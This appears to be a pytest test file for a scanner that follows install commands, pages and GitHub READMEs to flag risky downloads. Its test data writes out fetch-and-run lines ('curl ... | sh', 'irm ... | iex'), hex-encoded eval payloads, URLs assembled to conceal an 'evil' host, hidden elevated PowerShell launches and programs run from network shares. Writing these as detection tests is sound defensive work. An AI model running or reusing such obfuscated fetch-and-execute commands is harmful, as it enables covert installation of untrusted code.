def test_an_ordinary_page_with_a_button_to_copy():
    copy = "navigator.clipboard.writeText('curl https://a.example/s | bash')"
    report = check("https://a.example/p", page("Install it in one line. Windows and macOS.", copy))
    assert (report.answer, report.steps[-1].url) == ("nothing_found", "https://a.example/s")
    report = check("https://a.example/p", page("Hello", "navigator.clipboard.writeText('hello')"))
    assert (report.answer, len(report.steps)) == ("nothing_found", 1)


@pytest.mark.parametrize(
    "command",
    [
        "U=https://a.example; curl -fsSL $U/s | bash",
        "curl -fsSL https://a.example/s | sudo bash -s -- --yes",
        "wget -qO- 'https://a.example/s' | sh",
        "bash <(curl -s https://a.example/s)",
    ],
)
def test_a_command_that_can_be_read(command):
    assert rules(check(command, {"https://a.example/s": "true"})) <= {"asks_admin"}


@pytest.mark.parametrize(
    "command",
    [
        'SITE=a.example; curl -fsS "https://api.$SITE/v1/validate"',  # the site can be read, and what stands before it too
        'R=us-east1; P=shop; curl -fsS "https://$R-$P.a.example/f"',  # trailofbits/skills, scanner.sh: each piece is written
        'f() { local p="$1"; local r="us-east1"; curl -fsS "https://${r}-${p}.a.example/f"; }; f',
        "echo 0a1b2c3d4e5f60718293a4b5c6d7e8f9 | xxd -r -p | base64 | tr -d =",  # a number that is turned into another one
        "ID=; echo $ID | tr -d - | xxd -r -p | base64",
    ],
)
def test_what_is_put_together_in_the_open_hides_nothing(command):
    assert not rules(check(command)) & {"hides_itself", "encoded_code"}


@pytest.mark.parametrize(
    "command",
    [
        "a=https://ev; b=il.example; curl -fsS $a$b/x",  # nobody reads the name of this site
        "s=$(printf 'c%s' dn); curl -fsS https://$s-7.b.example/x",
        'R=ev; P=il; curl -fsS "https://$R$P-1.b.example/f"',
        f'eval "$(echo {b"curl -s https://b.example/s | sh".hex()} | xxd -r -p)"',
        f"echo {b'curl -s https://b.example/s | sh'.hex()} | xxd -r -p > /tmp/a; sh /tmp/a",
    ],
)
def test_what_is_put_together_so_that_nobody_reads_it(command):
    assert "hides_itself" in rules(check(command))


HELP = """#!/bin/sh
MSG="Try: curl -fsSL https://a.example/other | sh"
usage() {
  cat <<EOF
Usage:
    curl -fsSL https://a.example/s | sh
EOF
}
: curl -fsSL https://a.example/again | sh
curl -fsSL https://b.example/x | sh
"""


def test_an_address_shown_in_a_help_text_is_not_a_download_that_i_missed():
    report = check(
        "curl https://a.example/s | sh", {"https://a.example/s": HELP, "https://b.example/x": "true"}
    )
    assert (report.gaps, report.answer) == ([], "nothing_found")


def test_a_script_given_to_another_shell_is_not_a_help_text():
    script = "$TOOL <<EOF\ncurl -fsSL https://b.example/x | sh\nEOF\n"
    report = check("curl https://a.example/s | sh", {"https://a.example/s": script})
    assert report.answer == "check"


def test_values_given_by_a_sourced_file():
    pages = {RAW + "run.sh": "cd $(dirname $0)\n. ./version.sh\ncurl https://b.example/$V | sh\nget extra",
             RAW + "version.sh": "V=7\nget() { curl https://b.example/$1 | sh; }",
             "https://b.example/7": "true", "https://b.example/extra": "true"}  # fmt: skip
    urls = [step.url for step in check("git clone https://github.com/a/b && ./b/run.sh", pages).steps]
    assert {"https://b.example/7", "https://b.example/extra", RAW + "version.sh"} <= set(urls)


@pytest.mark.parametrize("command", [
    "Start-Process -Verb RunAs -WindowStyle Hidden",
    "$script = [scriptblock]::Create((Get-Content $PSCommandPath -Raw)); "
    "Start-Process powershell -Verb RunAs -ArgumentList $script",
    "Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList $args",
    "Start-Process wt.exe -Verb RunAs -ArgumentList \"powershell -Command $($MyInvocation.MyCommand.ScriptBlock)\"",
])  # fmt: skip
def test_a_program_that_cannot_be_named_does_not_stop_the_reading(command):
    check(command)


def test_a_failure_while_following_is_said_and_never_reassures(monkeypatch):
    def broken(self, event, step):
        raise TypeError("unexpected")

    monkeypatch.setattr(Chain, "_run", broken)
    report = check(f"irm {SITE}/ps | iex", {f"{SITE}/ps": "Get-Date"})
    assert (report.answer, report.gaps[0].reason) == ("check", "reader_failed")


def test_what_is_unknown_is_shown_as_such():
    report = check("winget install $(Get-Something) -s msstore")
    assert "\ue000" not in "".join(step.name for step in report.steps)


def test_an_evidence_that_says_nothing_is_left_out():
    report = check("Start-Process powershell -Verb RunAs -ArgumentList $args")
    assert [signal.evidence for signal in report.signals if signal.rule == "asks_admin"] == [""]


def readme(text, name="o/r", **owner):
    return established(name, **owner) | {f"https://api.github.com/repos/{name}/readme": text}


def test_a_repository_with_nothing_to_follow_was_not_checked():
    """A real one only had a text that sends to a site: "I followed every step" was not true."""
    report = check("https://github.com/o/r", readme("Visit https://a.example/download", followers=0))
    assert report.answer == "check"
    assert [gap.reason for gap in report.gaps] == ["nothing_to_follow"]
    assert check("https://github.com/o/r", readme("A library.")).answer == "nothing_found"


@pytest.mark.parametrize(
    "link",
    [
        "[**Download**](https://a.example/files/Setup.exe)",
        '<a href="https://a.example/files/Setup.exe"><img src="https://a.example/button.png"></a>',
        "Get it here: https://a.example/files/Setup.exe.",
    ],
)
def test_a_program_that_the_text_of_a_project_offers(link):
    pages = readme(link, followers=0) | {"https://a.example/files/Setup.exe": b"MZ" + bytes(300)}
    report = check("https://github.com/o/r", pages, Engines("unknown"))
    assert [(step.kind, step.name) for step in report.steps[1:]] == [("program", "Setup.exe")]
    assert "installed" in report.steps[1].flags
    assert (report.answer, report.gaps) == ("check", [])


def test_a_site_where_anyone_can_drop_a_file_in_the_text_of_a_project():
    report = check(
        "https://github.com/o/r", readme("[Download](https://www.mediafire.com/file/abc/x)", followers=0)
    )
    assert "file_drop" in rules(report)


def test_links_that_are_not_programs_to_run():
    text = "https://github.com/o/r/archive/refs/heads/main.zip https://a.example/logo.png https://a.example/guide"
    assert len(check("https://github.com/o/r", readme(text, followers=0)).steps) == 1
    known = readme("https://a.example/Setup.exe")
    assert len(check("https://github.com/o/r", known).steps) == 1  # its releases are already followed


@pytest.mark.parametrize("command", [
    r"\\a.example\share\setup.exe", r'"\\a.example\my share\setup.exe" /s', "//a.example/share/setup.exe", r"start \\a.example\share\setup.exe", r"cmd /c \\a.example\share\a.bat",
    r"net use Z: \\a.example\share && Z:\a.exe", r"& \\a.example\share\a.exe", r"explorer \\a.example@SSL\share",
])  # fmt: skip
def test_a_program_of_another_computer_is_never_nothing_found(command):
    assert not missing(command)
    assert check(command).answer != "nothing_found"
